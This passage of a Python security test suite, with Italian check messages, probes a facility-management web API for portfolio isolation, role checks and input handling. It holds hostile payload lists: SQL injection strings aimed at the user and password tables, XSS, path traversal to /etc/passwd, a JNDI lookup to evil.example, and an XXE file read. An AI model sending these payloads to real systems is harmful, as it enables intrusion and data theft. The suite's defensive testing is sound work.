bad=[(p,anna.post(p,EXTRA_POST[p])[0]) for p in ADMIN_ONLY];bad=[x for x in bad if x[1]!=403];check("MANAGER: creare portafogli, cambiare date d'ingresso, chiudere appartenenze, aggiornare i dati dal registro → 403 (aggiungere e togliere edifici: v0.4.29, sul proprio portafoglio)",not bad,bad)
c,j=anna.post("/api/users/1/display-name",{"display_name":"Amministratore Finto"});check("MANAGER: non cambia il nome di un altro utente",c==403,(c,j))
c,j=lea.post("/api/users/2/display-name",{"display_name":"Anna Finta"});check("ANALYST: non cambia il nome di un altro utente",c==403,(c,j))
c,j=anna.post("/api/auth/me/display-name",{"display_name":"capo"});check("non si può prendere come nome visualizzato il nome di un altro utente",c==409,(c,j))
c,j=anna.post("/api/auth/me/display-name",{"display_name":"Anna Bianchi","role":"ADMIN","id":1,"username":"capo","disabled":0});c2,me,_=anna.get("/api/auth/me")
check("campi in più nella richiesta (role, id, username) non cambiano nulla",c==200 and me["role"]=="MANAGER" and me["username"]=="anna" and sql("SELECT COUNT(*) FROM fm_users WHERE role='ADMIN'")[0][0]==1,(c,j,me))
c,j=anna.post("/api/assets",dict(VAL[0]["body"],name="Campi in più",created_by=1,portfolio_id=1,id=9999,approved_by=1,status="APPROVED"));check("campi in più in una scrittura: ignorati",c==200 and not sql("SELECT 1 FROM fm_resource_scopes WHERE resource_id=9999"),(c,j))
check("nessuna rotta di rete crea utenti, cambia ruoli o concede portafogli",not[r for r in ROUTES if re.search(r"user|role|grant|permission|password",r[1]) and r[1] not in("/api/users/{uid:long}/display-name",)],[r for r in ROUTES if "user" in r[1]])
b1=dict(next(v["body"] for v in VAL if v["path"]=="/api/fm/budgets"),amount_chf="1234.00",cost_type="OPEX",service_code="ACQ")
c,j=anna.post("/api/fm/budgets",b1);bid=(j or {}).get("id") if isinstance(j,dict) else None
c2,j2=anna.post("/api/fm/budgets/approve",{"portfolio_id":1,"budget_id":bid,"evidence_ref":"da sola"});check("quattro occhi: chi propone un budget non lo approva",c==200 and c2 in(403,409),(c,j,c2,j2))
BASE=fingerprint()

INJ_EARLY=["' OR '1'='1","1; DROP TABLE fm_users;--","%","_","\\","<script>alert(1)</script>","A"*5000,"\u202e\ufeff","../../etc/passwd"]
# ---------------------------------------------------------------- isolation between portfolios
sec("Isolamento tra portafogli")
c,j,_=bruno.get("/api/portfolios");check("bruno vede solo il portafoglio B",c==200 and [p["id"] for p in j]==[2],j)
c,j,_=zeno.get("/api/portfolios");check("zeno (nessun portafoglio) vede un elenco vuoto",c==200 and j==[],j)
c,j,_=capo.get("/api/portfolios");check("l'amministratore li vede entrambi",c==200 and sorted(p["id"] for p in j)==[1,2],j)
for who_,s in(("bruno (portafoglio B)",bruno),("zeno (nessun portafoglio)",zeno)):
    res=[(t,)+s.get(url(t))[::2] for t in SCOPED];bad=[(t,c) for t,c,b in res if c!=403];leak=[t for t,c,b in res if any(m.encode() in b for m in MARK)]
    check(f"{who_}: le {len(SCOPED)} viste del portafoglio A rispondono 403",not bad,bad);check(f"{who_}: nessun dato di A nelle risposte",not leak,leak)
    bad=[]
    for v in WRITES:
        c,j=s.post(v["path"],v["body"])
        if not refused(v["path"],c):bad.append((v["path"],c,j))
    check(f"{who_}: le {len(WRITES)} scritture sul portafoglio A rispondono 403",not bad,bad)
# bruno uses HIS portfolio number with A's building and A's objects
res=[]
for t in SCOPED:
    for label,u in(("edificio e oggetti di A",url(t,pid=2)),("edificio B, oggetti di A",url(t,pid=2,bid=2))):
        c,j,b=bruno.get(u);res.append((label,u,c,b))
leak=[(l,u,c) for l,u,c,b in res if any(m.encode() in b for m in MARK)];check(f"bruno con il proprio numero di portafoglio e gli identificativi di A ({len(res)} letture): nessun dato di A",not leak,leak)
direct=[(u,c) for l,u,c,b in res if c==200 and re.search(r"/(orders|evidence)/1|point_id=1|building_id=1|building=1|/building/1",u)];check("…e ogni lettura che nomina un oggetto di A è rifiutata",not direct,direct)
REF=("asset_id","order_id","plan_id","meter_id","contract_id","supplier_id","budget_id","item_id","device_id","point_id","rule_id","case_id","resource_id","balance_id","area_id","membership_id","work_order_id","parent_asset_id")
bad=[];n=0
for v in WRITES:
    for label,body in(("edificio di A",dict(v["body"],portfolio_id=2)),("edificio B, oggetti di A",dict(v["body"],portfolio_id=2,**({"building_id":2} if "building_id" in v["body"] else {})))):
        foreign=body.get("building_id")==1 or any(body.get(k) is not None for k in REF) or re.search(r"/\d+/",v["path"])
        if not foreign or v["path"] in PROBE_SKIP:continue
        n+=1;c,j=bruno.post(v["path"],body)
        if c==200:bad.append((label,v["path"],j))
check(f"bruno scrive nel proprio portafoglio nominando edificio o oggetti di A ({n} tentativi): nessuno accettato",not bad,bad)
bad=[];n=0
for v in WRITES:   # anna (A) tries to attach B's building to her own portfolio's writes
    if "building_id" in v["body"] and v["path"] not in PROBE_SKIP:
        n+=1;c,j=anna.post(v["path"],dict(v["body"],building_id=2))
        if c==200:bad.append((v["path"],j))
check(f"anna scrive nel proprio portafoglio nominando l'edificio di B ({n} tentativi): nessuno accettato",not bad,bad)
# An outsider must not learn which numbers exist: an object that does not exist is refused exactly like one that does.
bad=[];n=0
for v in WRITES:
    body={k:(999999 if k in REF and x is not None else x) for k,x in v["body"].items()};path=re.sub(r"/\d+/","/999999/",v["path"])
    if body==v["body"] and path==v["path"] or v["path"] in PROBE_SKIP:continue
    n+=1;c,j=bruno.post(path,body)
    if not refused(v["path"],c):bad.append((path,c,j))
check(f"bruno nomina oggetti inesistenti nel portafoglio A ({n} scritture): stessa risposta 403, nessun indizio su quali numeri esistono",not bad,bad)
bad=[(u,c) for u,c in((u,bruno.get(u)[0]) for u in("/api/fm/1/orders/999999","/api/fm/1/orders/999999/events","/api/fm/1/evidence/999999","/api/fm/1/telemetry/series?point_id=999999"+WIN,"/api/fm/1/energy/profile?point_id=999999"+WIN,
    "/api/fm/1/building/999999","/api/fm/1/alarms/building/999999","/api/portfolio/1/building/999999/management","/api/portfolio/1/building/999999/membership","/api/fm/1/energy/board?building=999999","/api/fm/1/orders?building=999999")) if c!=403]
check("…e lo stesso vale per le letture",not bad,bad)
bad=[(u,c) for u,c in((u,bruno.get(u)[0]) for u in("/api/fm/2/orders/1","/api/fm/2/orders/999999","/api/fm/2/evidence/1","/api/fm/2/evidence/999999")) ]
check("nel proprio portafoglio, un oggetto di A e uno inesistente danno la stessa risposta",bad[0][1]==bad[1][1] and bad[2][1]==bad[3][1] and all(c in(403,404) for u,c in bad),bad)
for name,pid in(("0",0),("negativo",-1),("inesistente",999999),("enorme",2**63-1),("oltre 64 bit",2**70),("testo","1%20OR%201=1"),("decimale","1.0"),("con spazio","1%20"),("esadecimale","0x1")):
    c,j,b=bruno.get(f"/api/portfolio/{pid}/overview");check(f"numero di portafoglio {name}: nessun dato ({c})",c in(400,403,404) and not any(m.encode() in b for m in MARK),(c,b[:120]))
# v0.4.6 · one-click verification and rejection of invoices
inv=lambda ref:dict(next(v["body"] for v in VAL if v["path"]=="/api/documents"),document_ref=ref)
c,j=anna.post("/api/documents",inv("SEC-1"));doc=(j or {}).get("id") if isinstance(j,dict) else None;check("anna registra una fattura",c==200 and doc,(c,j))
c,j=anna.post(f"/api/documents/{doc}/verify",{"portfolio_id":1,"verification_ref":"da sola"});check("chi registra una fattura non la verifica (quattro occhi)",c==403,(c,j))
for who_,s_ in(("bruno (altro portafoglio)",bruno),("zeno (nessun portafoglio)",zeno),("lea (sola lettura)",lea)):
    c,j=s_.post(f"/api/documents/{doc}/reject",{"portfolio_id":1,"reason":"non mia"});c2,j2=s_.post(f"/api/documents/{doc}/verify",{"portfolio_id":1,"verification_ref":"non mia"})
    check(f"{who_}: non respinge e non verifica la fattura di A",c==403 and c2==403,(c,j,c2,j2))
c,j=bruno.post(f"/api/documents/{doc}/reject",{"portfolio_id":2,"reason":"con il mio portafoglio"});check("bruno con il proprio portafoglio e la fattura di A: rifiutato",c==403,(c,j))
check("la fattura è ancora da verificare",sql("SELECT verification_status,document_ref FROM fm_documents WHERE id=?",(doc,))==[("PENDING","SEC-1")])
c,j=anna.post(f"/api/documents/{doc}/reject",{"portfolio_id":1,"reason":""});check("respingere senza motivo: rifiutato",c==400,(c,j))
c,j=capo.post(f"/api/documents/{doc}/reject",{"portfolio_id":1,"reason":"Importo errato <script>alert(1)</script>"});check("un collega la respinge con il motivo",c==200 and j["status"]=="REJECTED" and not j["withdrawn"],(c,j))
c,j=capo.post(f"/api/documents/{doc}/verify",{"portfolio_id":1,"verification_ref":"dopo"});check("una fattura respinta non si verifica più",c==409,(c,j))
c,j,b=bruno.get("/api/fm/1/invoice-context");c2,j2,b2=bruno.get("/api/fm/2/invoice-context?building=1");c3,j3,b3=bruno.get("/api/fm/2/invoice-context")
check("fornitori e contratti di A non sono proposti a chi è fuori",c==403 and c2==403 and c3==200 and not any(m.encode() in b+b2+b3 for m in MARK),(c,c2,c3,b3[:200]))
A_DOC=next(v["body"] for v in VAL if v["path"]=="/api/documents");dq="supplier="+urllib.parse.quote(A_DOC["supplier"])+"&ref="+urllib.parse.quote(A_DOC["document_ref"])+"&amount="+A_DOC["gross_chf"]+"&date="+A_DOC["document_date"]
c,j,b=anna.get("/api/fm/1/invoice-duplicates?"+dq);check("avviso di doppione: anna riconosce la fattura del proprio portafoglio",c==200 and j["exact"] and j["exact"]["document_ref"]==A_DOC["document_ref"],(c,j))
c,j,b=bruno.get("/api/fm/2/invoice-duplicates?"+dq);c2,j2,b2=bruno.get("/api/fm/1/invoice-duplicates?"+dq)
check("avviso di doppione: bruno non scopre che la fattura di A esiste",c==200 and j=={"exact":None,"similar":[]} and c2==403,(c,j,c2))
bad=[(x[:20],c) for x,c in((x,anna.get("/api/fm/1/invoice-duplicates?supplier="+urllib.parse.quote(x)+"&ref="+urllib.parse.quote(x)+"&amount="+urllib.parse.quote(x)+"&date="+urllib.parse.quote(x))[0]) for x in INJ_EARLY) if c not in(200,414)]
check("avviso di doppione: testi ostili nei quattro campi non danno errori interni (200, o 414 se l'indirizzo è troppo lungo)",not bad,bad)
c,j,b=bruno.get("/api/fm/2/diagnostics?building=1");check("diagnostica del proprio portafoglio filtrata sull'edificio di A: rifiutata",c==403 and not any(m.encode() in b for m in MARK),(c,b[:120]))
c,j,b=bruno.get("/api/fm/2/diagnostics");check("diagnostica del proprio portafoglio: nessun dato di A",c==200 and not any(m.encode() in b for m in MARK),(c,b[:200]))
c,j,b=anna.get("/api/fm/1/diagnostics");check("diagnostica di A per anna: funziona e trova i dati di A",c==200 and len(j["rules"])==9,(c,b[:200]))
c,j=anna.post("/api/buildings/registry-check",{"portfolio_id":1,"building_id":1});check("registro federale irraggiungibile durante il confronto: nessun dato inventato, tentativo annotato",c==200 and j["asked"]==0 and j["failed"]==1 and j["overview"]["items"][0]["state"]=="NEVER" and j["overview"]["items"][0]["last_error"] and not j["overview"]["items"][0]["differences"],(c,j))
c,j=capo.post("/api/buildings/registry-apply",{"portfolio_id":1,"building_id":1,"fields":["municipality"],"keep":[],"checked_at_utc":""});check("aggiornare senza un confronto riuscito: rifiutato anche all'amministratore",c in(400,409) and sql("SELECT municipality FROM buildings WHERE id=1")[0][0]=="Mendrisio",(c,j))
c,h,b=raw("GET","/api/fm/1/evidence/1",{},None,bruno.o);check("allegato di A: bruno non lo scarica",c==403 and b"%PDF" not in b,(c,b[:60]))
c,h,b=raw("GET","/api/fm/2/evidence/1",{},None,bruno.o);check("allegato di A chiesto con il portafoglio B: rifiutato",c in(403,404) and b"%PDF" not in b,(c,b[:60]))
c,h,b=raw("GET","/api/fm/1/evidence/1",{},None,anna.o);check("allegato di A: anna lo scarica, come file e non come pagina",c==200 and b.startswith(b"%PDF") and "attachment" in h.get("Content-Disposition","") and h.get("X-Content-Type-Options")=="nosniff",(c,h))
c,j=bruno.post("/api/fm/orders",dict(next(v["body"] for v in VAL if v["path"]=="/api/fm/orders"),portfolio_id=2,building_id=2,asset_id=None,title="Ordine di B",assignee="anna"));check("bruno non assegna un lavoro di B a un utente che non ha accesso a B",c==400,(c,j))
c,j=bruno.post("/api/fm/orders",dict(next(v["body"] for v in VAL if v["path"]=="/api/fm/orders"),portfolio_id=2,building_id=2,asset_id=None,title="Ordine di B a una ditta",assignee="Idraulica Rossi SA"));check("…ma può ancora assegnarlo a una ditta esterna scritta a mano",c==200,(c,j))
key=idem();body=dict(next(v["body"] for v in VAL if v["path"]=="/api/fm/orders"),title="Ordine con chiave riusata")
c,j=anna.post("/api/fm/orders",body,headers={"Idempotency-Key":key});c2,j2=bruno.post("/api/fm/orders",body,headers={"Idempotency-Key":key})
check("la chiave di idempotenza di anna non fa leggere a bruno la risposta di anna",c==200 and c2==403 and "Ordine con chiave" not in json.dumps(j2),(c,c2,j2))
c2,j2=bruno.post("/api/fm/orders",dict(body,portfolio_id=2,building_id=2,asset_id=None),headers={"Idempotency-Key":key});check("…nemmeno ripetendola sul proprio portafoglio",not(c2==200 and isinstance(j2,dict) and j2==j),(c2,j2))
AFTER=fingerprint();c,j,_=anna.get("/api/fm/1/orders");mine=[o for o in (j.get("items") or j.get("orders") or []) ] if isinstance(j,dict) else []
print(f"     righe di dati prima/dopo gli attacchi: {BASE[1]} / {AFTER[1]} (le righe in più vengono da 3 operazioni legittime: 1 ordine di anna, 2 di bruno nel proprio portafoglio)")
a_rows=lambda:sql("SELECT resource_type,COUNT(*) FROM fm_resource_scopes WHERE portfolio_id=1 GROUP BY 1 ORDER BY 1")
check("nessun oggetto è stato creato nel portafoglio A da chi non vi ha accesso",not sql("SELECT 1 FROM fm_resource_scopes WHERE portfolio_id=1 AND created_by NOT IN (SELECT id FROM fm_users WHERE username IN ('anna','capo'))"),a_rows())
foreign_rows=[]
for (t,) in sql("SELECT name FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%'"):
    cols=[r[1] for r in sql(f'PRAGMA table_info("{t}")')]
    for by in("created_by","requested_by","uploaded_by","actor_user_id","recorded_by"):
        if "portfolio_id" in cols and by in cols:
            n=sql(f'SELECT COUNT(*) FROM "{t}" WHERE portfolio_id=1 AND {by} IS NOT NULL AND {by} NOT IN (SELECT id FROM fm_users WHERE username IN (\'anna\',\'capo\'))')[0][0]
            if n:foreign_rows.append((t,by,n))
check("in nessuna tabella c'è una riga del portafoglio A scritta da chi non vi ha accesso",not foreign_rows,foreign_rows)
check("nessun oggetto di A è finito nel portafoglio B",not sql("SELECT 1 FROM fm_resource_scopes a JOIN fm_resource_scopes b ON a.resource_type=b.resource_type AND a.resource_id=b.resource_id WHERE a.portfolio_id=1 AND b.portfolio_id=2"))

# ---------------------------------------------------------------- hostile requests
sec("Richieste malevole")
BASE=fingerprint()
for name,host,want in(("altro sito (attacco DNS rebinding)","evil.example",400),("altro sito con la porta giusta","evil.example:%d"%PORTA,400),("indirizzo di rete locale","192.168.1.10:%d"%PORTA,400),("localhost.evil.example","localhost.evil.example",400),("vuoto","",400),("localhost","localhost:%d"%PORTA,200),("127.0.0.1","127.0.0.1:%d"%PORTA,200)):
    c,h,b=raw("GET","/api/health",{},None,None,host=host);check(f"intestazione Host «{name}» → {c}",c==want,(c,b[:80]))
# v0.4.43.2 correction cycle 1 (weak test): the check used `ss` and was a vacuous True where `ss` is missing. It now reads the LISTEN sockets of THIS network namespace from /proc/net/tcp(6) (no `ss`) and requires at least one listener on the port, all of them on loopback
def _ascolti(porta):
    out = []
    for f, loop in (("/proc/net/tcp", {"0100007F"}), ("/proc/net/tcp6", {"00000000000000000000000001000000"})):
        try:
            rows = open(f).read().split("\n")[1:]
        except OSError:
            continue
        for r in rows:
            c = r.split()
            if len(c) > 3 and c[3] == "0A" and int(c[1].rpartition(":")[2], 16) == porta:
                out.append(c[1].rpartition(":")[0] in loop)
    return out
_asc = _ascolti(PORTA)
check("il programma ascolta solo su questo computer (non sugli altri indirizzi di rete)", len(_asc) >= 1 and all(_asc), "ascolti su loopback: %s" % _asc)
for p in["/appsettings.json","/data/swissfm.sqlite","/swissfm.sqlite","/..%2fappsettings.json","/%2e%2e/%2e%2e/etc/passwd","/assets/..%2f..%2f..%2fappsettings.json","/assets/%2e%2e%5c%2e%2e%5cappsettings.json","/db/schema/auth_schema.sql","/.env","/.git/config","/src/SwissFm.Api/Program.cs","/api/../data/swissfm.sqlite","//etc/passwd","/api/fm/1/evidence/..%2f..%2f1"]:
    c,h,b=raw("GET",p,{},None,anna.o);check(f"GET {p} non espone file ({c})",not(b.startswith(b"SQLite format") or b"root:" in b or b"CREATE TABLE" in b or b"ConnectionStrings" in b or b"Logging" in b or b"app.MapGet" in b),(c,b[:80]))
INJ=["' OR '1'='1","1; DROP TABLE fm_users;--","\" OR \"\"=\"","1 UNION SELECT username,password_hash FROM fm_net_passwords--","%27%20OR%201=1--","';ATTACH DATABASE '/tmp/x' AS x;--","../../etc/passwd","<script>alert(1)</script>","%00","\u202e\ufeff","{{7*7}}","${jndi:ldap://evil.example/a}","A"*5000]
bad=[];n=0
for t,params in(("/api/fm/1/orders",("status","priority","q","sort","dir","mine","due_from","due_to","building","page","page_size","overdue")),("/api/fm/1/plans",("status","building","page","page_size")),("/api/fm/1/controls",("result","building")),("/api/fm/1/alarms",("status","severity","building")),
                 ("/api/fm/1/telemetry/series",("point_id","from","to","limit")),("/api/fm/1/energy/profile",("point_id","from","to")),("/api/fm/1/energy/hdd-summary",("building_id","from","to","station","method")),("/api/portfolio/1/overview",("year","region")),("/api/fm/1/queue",("as_of",)),("/api/geo/coordinates",("q",))):
    for p in params:
        for x in INJ:
            n+=1;c,h,b=raw("GET",t+"?"+p+"="+urllib.parse.quote(x),{},None,anna.o)
            if c>=500 or c==0 or b"SQLite" in b or b"syntax error" in b or b"   at " in b or b"PBKDF2" in b:bad.append((t,p,x[:30],c,b[:80]))
check(f"iniezioni nei parametri di ricerca ({n} richieste): nessun errore interno, nessun dettaglio tecnico",not bad,bad[:5])
check("…e gli utenti ci sono ancora tutti",sql("SELECT COUNT(*) FROM fm_users")[0][0]==8)
bad=[];n=0
for v in WRITES:
    for k,val in list(v["body"].items()):
        if not isinstance(val,str):continue
        for x in INJ[:6]+INJ[7:9]:
            n+=1;c,j=anna.post(v["path"],dict(v["body"],**{k:x}))
            if (c>=500 and v["path"] not in DISABLED) or c==0 or "SQLite" in json.dumps(j) or "   at " in json.dumps(j):bad.append((v["path"],k,x[:30],c,str(j)[:80]))
check(f"iniezioni nei campi di testo delle scritture ({n} richieste): nessun errore interno",not bad,bad[:5])
check("…le tabelle degli utenti e delle password sono intatte",sql("SELECT COUNT(*) FROM fm_users")[0][0]==8 and sql("SELECT COUNT(*) FROM fm_net_passwords")[0][0]==8 and sql("SELECT COUNT(*) FROM fm_users WHERE role='ADMIN'")[0][0]==1)
c,j=anna.post("/api/assets",dict(VAL[0]["body"],name="<img src=x onerror=alert(1)>"));c2,h,b=raw("GET","/api/fm/1/building/1",{},None,anna.o)
check("testo con codice HTML: restituito come dato JSON, mai come pagina",h.get("Content-Type","").startswith("application/json") and h.get("X-Content-Type-Options")=="nosniff",(c,h.get("Content-Type")))
def rp(name,data,headers=None,method="POST",path="/api/fm/orders",want=range(400,500)):
    hh={"Content-Type":"application/json","X-CSRF-Token":anna.csrf,"Idempotency-Key":idem()};hh.update(headers or {})
    c,h,b=raw(method,path,hh,data,anna.o);check(f"{name} → {c}",(c in want or c==0) and b"   at " not in b and b"Exception" not in b and b"/home/" not in b and b"C:\\" not in b,(c,b[:200]))
rp("JSON troncato",b'{"portfolio_id":1,"title":');rp("corpo vuoto",b"");rp("non JSON",b"ciao");rp("tipo sbagliato",b'{"portfolio_id":"uno"}');rp("lista al posto di oggetto",b"[1,2,3]");rp("null",b"null")
rp("JSON annidato 5000 livelli",b"["*5000+b"]"*5000);rp("corpo da 20 MB",b'{"portfolio_id":1,"title":"'+b"a"*(20*1024*1024)+b'"}');rp("chiave ripetuta portfolio_id (1 poi 2)",b'{"portfolio_id":2,"portfolio_id":1,"building_id":1}',want=range(400,500))
rp("numero fuori scala",b'{"portfolio_id":1e999,"building_id":1}');rp("UTF-8 non valido",b'{"portfolio_id":1,"title":"\xff\xfe"}');rp("senza chiave di idempotenza",json.dumps(VAL[5]["body"]).encode(),{"Idempotency-Key":""})
rp("Content-Type XML",b"<?xml version='1.0'?><!DOCTYPE x [<!ENTITY e SYSTEM 'file:///etc/passwd'>]><x>&e;</x>",{"Content-Type":"application/xml"},path="/api/fm/budgets")
rp("modulo di un altro sito (form-urlencoded)",b"portfolio_id=1&building_id=1",{"Content-Type":"application/x-www-form-urlencoded"},path="/api/fm/budgets")
for m in("PUT","DELETE","PATCH"):
    c,h,b=raw(m,"/api/fm/1/orders/1",{"Cookie":"swissfm_net_sid="+anna.cookie(),"X-CSRF-Token":anna.csrf,"Content-Type":"application/json"},b"{}");check(f"{m} su un ordine → {c} (nessuna modifica o cancellazione per questa via)",c in(404,405),c)
c,h,b=raw("TRACE","/api/health");check(f"TRACE → {c}",c in(404,405,501,400),c)
# v0.4.19: the server routed a method written in lower or mixed case like the real one, while origin, CSRF and the check on texts compared it exactly: refused
for m in("post","Post","pOST"):
    ck={"Cookie":"swissfm_net_sid="+anna.cookie(),"Content-Type":"application/json","Idempotency-Key":idem()}
    c1,h1,b1=raw(m,"/api/fm/suppliers",dict(ck,**{"X-CSRF-Token":"sbagliato"}),json.dumps({"portfolio_id":1,"name":"Metodo minuscolo SA","contact":"x"}).encode())
    c2,h2,b2=raw(m,"/api/fm/suppliers",dict(ck,**{"X-CSRF-Token":anna.csrf,"Origin":"http://evil.example"}),json.dumps({"portfolio_id":1,"name":"Metodo minuscolo SA","contact":"x"}).encode())
    c3,h3,b3=raw(m,"/api/fm/suppliers",dict(ck,**{"X-CSRF-Token":anna.csrf}),json.dumps({"portfolio_id":1,"name":"Metodo minuscolo SA","contact":"ZQ\u0000\u202eexe.txt"}).encode())
    check(f"metodo «{m}»: token sbagliato → {c1}, altra origine → {c2}, testo con byte nullo → {c3} (mai eseguito: un metodo scritto così non esiste)",c1==405 and c2==405 and c3==405,(c1,c2,c3,b3[:120]))
c,h,b=raw("head","/");check(f"«head» sulla pagina → {c} (era un errore interno)",c==405,c)
check("nessun fornitore creato con il metodo in minuscolo",sql("SELECT COUNT(*) FROM fm_suppliers_v030 WHERE name='Metodo minuscolo SA'")[0][0]==0)
c,h,b=raw("GET","/api/expenses",{},None,anna.o);c2,h2,b2=raw("GET","/api/summary",{},None,anna.o);check("le vecchie rotte senza portafoglio restano chiuse (410)",c==410 and c2==410 and not b and not b2,(c,c2))
pdf=b"%PDF-1.4\n1 0 obj<<>>endobj\ntrailer<<>>\n%%EOF"
def up(name,mt,content,expect):
    c,j=anna.post("/api/fm/evidence",{"portfolio_id":1,"building_id":1,"kind":"work_order","resource_id":1,"filename":name,"media_type":mt,"base64":base64.b64encode(content).decode(),"evidence_ref":"prova"});check(f"allegato {name} ({mt}) → {c}",(c==200)==expect and c<500,(c,j))
up("../../fuori.pdf","application/pdf",pdf,False);up("..\\..\\fuori.pdf","application/pdf",pdf,False);up("programma.exe","application/octet-stream",b"MZ\x90\x00"+b"\0"*200,False);up("finto.pdf","application/pdf",b"MZ\x90\x00"+b"\0"*200,False)
up("pagina.html","text/html",b"<script>alert(1)</script>",False);up("disegno.svg","image/svg+xml",b"<svg xmlns='http://www.w3.org/2000/svg' onload='alert(1)'/>",False);up("pagina.pdf","text/html",pdf,False);up("normale.pdf","application/pdf",pdf,True)
HEAD=("X-Content-Type-Options","X-Frame-Options","Content-Security-Policy","Referrer-Policy","Cache-Control");bad=[]
for label,(c,h,b) in(("pagina",raw("GET","/")),("API pubblica",raw("GET","/api/health")),("401",raw("GET","/api/portfolios")),("403",raw("GET","/api/portfolio/1/overview",{},None,bruno.o)),("404",raw("GET","/api/non-esiste")),("400 Host",raw("GET","/api/health",{},None,None,host="evil.example")),("dati privati",raw("GET","/api/portfolio/1/overview",{},None,anna.o))):
    miss=[k for k in HEAD if k not in h]
    if miss or h.get("Cache-Control")!="no-store" or "Server" in h or "X-Powered-By" in h:bad.append((label,c,miss,h.get("Cache-Control"),h.get("Server")))
check("intestazioni di protezione su ogni risposta, errori compresi; dati privati mai in cache; nessuna firma del server",not bad,bad)
errs=[raw("GET","/api/portfolio/1/overview")[2],raw("GET","/api/portfolio/1/overview",{},None,bruno.o)[2],raw("GET","/api/fm/1/orders/999999",{},None,anna.o)[2],raw("GET","/api/fm/1/orders?page=abc",{},None,anna.o)[2]]
check("i messaggi d'errore non mostrano percorsi, nomi di tabelle o righe di codice",not any(re.search(rb"   at |\.cs:|/home/|[A-Z]:\\\\|SELECT |fm_[a-z_]+|Sqlite",e) for e in errs),errs)
# ---------------------------------------------------------------- v0.4.26: add buildings from the search (no internet here: a known building must not need the register)
sec("Aggiungere edifici (v0.4.26)")
c,j=capo.post("/api/portfolios",{"name":"Portafoglio C (prova aggiunta)"});PC=j.get("id") if isinstance(j,dict) else None;check("terzo portafoglio per la prova",c==200 and PC==3,(c,j))
sql("INSERT INTO buildings(egid,name,municipality,canton,source) VALUES(900000003,'Edificio noto Via Prova 3','Mendrisio','TI','manual')")
hk=lambda k:{"Idempotency-Key":k}
c,j=capo.post("/api/buildings/add",{"portfolio_id":PC,"egid":900000003,"valid_from":"2024-01-01"},headers=hk("sec-add-known-0000000001"))
check("edificio già nella banca dati: aggiunto senza registro (nessuna rete), nome salvato, created=false, shared=false",c==200 and j.get("created") is False and j.get("shared") is False and j.get("name")=="Edificio noto Via Prova 3" and j.get("located") is False and "membership_id" in j,(c,j))
c2,j2=capo.post("/api/buildings/add",{"portfolio_id":PC,"egid":900000003,"valid_from":"2024-01-01"},headers=hk("sec-add-known-0000000001"))
check("stessa chiave e stesso corpo: stessa risposta, una sola appartenenza",c2==200 and j2==j and sql("SELECT COUNT(*) FROM portfolio_buildings WHERE portfolio_id=? AND building_id=(SELECT id FROM buildings WHERE egid=900000003)",(PC,))[0][0]==1,(c2,j2))
c2,j2=capo.post("/api/buildings/add",{"portfolio_id":PC,"egid":900000003,"valid_from":"2025-01-01"},headers=hk("sec-add-known-0000000001"))
check("stessa chiave e corpo diverso → 409",c2==409,(c2,j2))
c2,j2=capo.post("/api/buildings/add",{"portfolio_id":PC,"egid":900000003},headers=hk("sec-add-known-0000000002"))
check("già nel portafoglio (altra chiave) → 409 con la frase di sempre",c2==409 and isinstance(j2,dict) and j2.get("error")=="L'edificio è già in questo portafoglio",(c2,j2))
c2,j2=capo.post("/api/buildings/add",{"portfolio_id":2,"egid":900000003,"valid_from":"2024-01-01"},headers=hk("sec-add-known-0000000003"))
check("edificio già in un altro portafoglio: aggiunto, shared=true",c2==200 and j2.get("shared") is True and j2.get("created") is False,(c2,j2))
nb=[]
for body in({"portfolio_id":PC,"egid":900000001,"valid_from":D(1)},{"portfolio_id":PC,"egid":900000001,"valid_from":"1899-12-31"},{"portfolio_id":PC,"egid":900000001,"valid_from":"2999-01-01"}):
    c2,j2=capo.post("/api/buildings/add",body,headers=hk(idem()))
    if c2!=400:nb.append((body["valid_from"],c2,j2))
check("data d'ingresso nel futuro o prima del 2000 → 400",not nb,nb)
c2,j2=capo.post("/api/buildings/add",{"portfolio_id":PC,"egid":900000001,"valid_from":D(0)},headers=hk("short"))
check("Idempotency-Key troppo corta → 400",c2==400,(c2,j2))
c2,j2=capo.post("/api/buildings/add",{"portfolio_id":PC,"egid":900000099},headers=hk(idem()))
check("EGID nuovo senza rete: il registro è irraggiungibile (502/503), nessun edificio scritto",c2 in(502,503) and sql("SELECT COUNT(*) FROM buildings WHERE egid=900000099")[0][0]==0,(c2,j2))
c2,j2=anna.post("/api/buildings/add",{"portfolio_id":2,"egid":900000003},headers=hk(idem()));check("MANAGER (v0.4.29): aggiungere a un portafoglio non suo → 403 (anche per un edificio noto)",c2==403,(c2,j2))
c2,j2=anna.post("/api/buildings/add",{"portfolio_id":1,"egid":900000003},headers=hk(idem()));check("MANAGER (v0.4.29): aggiungere al proprio portafoglio un edificio noto → 200 (prima 403)",c2==200 and j2.get("shared") is True and j2.get("created") is False,(c2,j2))
c2,j2=lea.post("/api/buildings/add",{"portfolio_id":1,"egid":900000003},headers=hk(idem()));check("ANALYST: aggiungere → 403",c2==403,(c2,j2))
c,j,_=capo.get(f"/api/portfolio/{PC}/egid-status?egids=900000003,900000001,900000099,900000003")
want=[{"egid":900000003,"known":True,"in_portfolio":True,"in_other":True},{"egid":900000001,"known":True,"in_portfolio":False,"in_other":True},{"egid":900000099,"known":False,"in_portfolio":False,"in_other":False}]
check("egid-status (amministratore): forma {items:[{egid,known,in_portfolio,in_other}]}, doppioni uniti",c==200 and j=={"items":want},(c,j))
bad=[(q,capo.get(f"/api/portfolio/{PC}/egid-status{q}")[0]) for q in("","?egids=","?egids=abc","?egids=1,,2","?egids=0","?egids=-5","?egids=10000000000","?egids="+",".join(str(900000000+i) for i in range(1,52)))];bad=[x for x in bad if x[1]!=400]
check("egid-status: elenco mancante, non valido o oltre 50 → 400",not bad,bad)
c,j,_=capo.get("/api/portfolio/987654/egid-status?egids=900000001");check("egid-status: portafoglio inesistente → 404",c==404,(c,j))
c,j,_=capo.get("/api/portfolio/2/egid-status?egids="+",".join(str(900000000+i) for i in range(1,51)));check("egid-status: 50 EGID accettati",c==200 and len(j["items"])==50,(c,str(j)[:100]))
c,j,b=bruno.get("/api/portfolio/2/egid-status?egids=900000001");check("MANAGER di un altro portafoglio (v0.4.29), sul proprio: egid-status → 200, senza nomi di edifici",c==200 and b"Segreta" not in b and b"name" not in b,(c,b[:100]))
c,j,b=bruno.get("/api/portfolio/1/egid-status?egids=900000001");check("MANAGER di un altro portafoglio, sul portafoglio A: egid-status → 403 e senza nomi",c==403 and b"Segreta" not in b,(c,b[:100]))
